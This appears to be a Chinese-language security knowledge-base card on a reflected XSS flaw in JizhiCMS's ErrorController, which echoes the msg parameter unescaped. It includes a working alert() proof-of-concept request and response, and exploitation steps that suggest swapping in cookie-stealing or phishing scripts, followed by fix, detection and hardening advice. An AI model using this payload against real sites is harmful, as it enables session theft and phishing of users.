---
id: web-generic-xss-jizhicms-error-msg-reflect
title: 极致CMS ErrorController index 直接 echo msg 的反射型 XSS
type: scenario
domain: web
path: web/generic/xss
technique: jizhicms-error-controller-msg-reflect-xss
tags:
- php
- jizhicms
- xss
- reflected-xss
- error-page
cve: []
severity: medium
confidence: high
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V922
  verified_at: '2026-11-17T19:51:48+08:00'
  notes: 已对照原文与图15/16核对：ErrorController::index($msg) 直接 echo 两次、图16 HackBar 以 /index.php/Error/index?msg=<script>alert(1)</script> 弹窗。修正原理表述：原稿断言'路由把 URL 第二段之后解析为方法参数'无法解释查询串传参，已改为'方法实参由框架分发、未经 frparam 过滤，原文以 ?msg= 实测'，并注明 FrPHP 版本差异。PoC 与截图一致，未实测。
url: /docs/web/generic/xss/web-generic-xss-jizhicms-error-msg-reflect/
draft: false
kb_aliases:
- 极致CMS 反射型 XSS
- ErrorController msg XSS
- 错误页 XSS
---

## 一句话结论

极致CMS 的 `Home\c\ErrorController::index($msg)` 把路由传入的 `$msg` 直接 `echo` 到页面，`?msg=<script>alert(1)</script>` 即可在错误提示页触发反射型 XSS。

## 原理

- `ErrorController` 继承 FrPHP 的 Controller，`index($msg)` 实现为：
  `echo '错误信息提示：<br/>'; echo $msg;`
- `$msg` 作为 `index($msg)` 的方法实参由框架分发进入输出，未经 `frparam` 过滤；原文（图 16）直接用 `?msg=<script>alert(1)</script>` 的请求即弹出 alert。FrPHP 各版本对路由段/查询参数的合并与传递方式可能不同，具体传参形式以目标实测为准。
- 输出没有 `htmlspecialchars`/实体化，`<script>` 作为 HTML 进入响应体，浏览器解析执行。
- 该页面通常用于错误提示，用户容易信任并点击带 payload 的链接；可用于钓鱼、窃取 Cookie 或结合其他业务接口发起 CSRF 式操作。

## 触发条件

- 目标为极致CMS/FrPHP，ErrorController 可访问（默认存在 `Error/index`）。
- 受害者点击构造好的链接，浏览器未开启 XSS 过滤/ CSP 未拦截内联脚本。

## 利用步骤

1. 构造链接：`/index.php/Error/index?msg=<script>alert(1)</script>`。
2. 诱导受害者访问；页面回显错误信息并执行脚本。
3. 替换 payload 为窃取 Cookie/跳转钓鱼页/发起后台请求的脚本。

## PoC

```http
GET /index.php/Error/index?msg=%3Cscript%3Ealert(1)%3C/script%3E HTTP/1.1
Host: target
```

```text
响应 HTML：
错误信息提示：<br/><script>alert(1)</script>
（文章截图：HackBar 访问后弹窗 1）
```

## 变体与关联

- 同一 MVC 框架下其他直接 `echo` 路由参数的错误/提示页同样可反射 XSS。
- 与会员发布 body 的存储型 XSS 同属输出未编码；本卡无需登录、利用更直接。

## 检测与防御

- 修复：`echo htmlspecialchars($msg, ENT_QUOTES, 'UTF-8')`，或统一在模板层做上下文转义。
- 检测：WAF 对 URL 中 `<script`、`onerror=` 等特征告警；日志审计 Error/index 的异常 msg。
- 加固：设置 CSP 与 `X-XSS-Protection`，Cookie 加 HttpOnly。
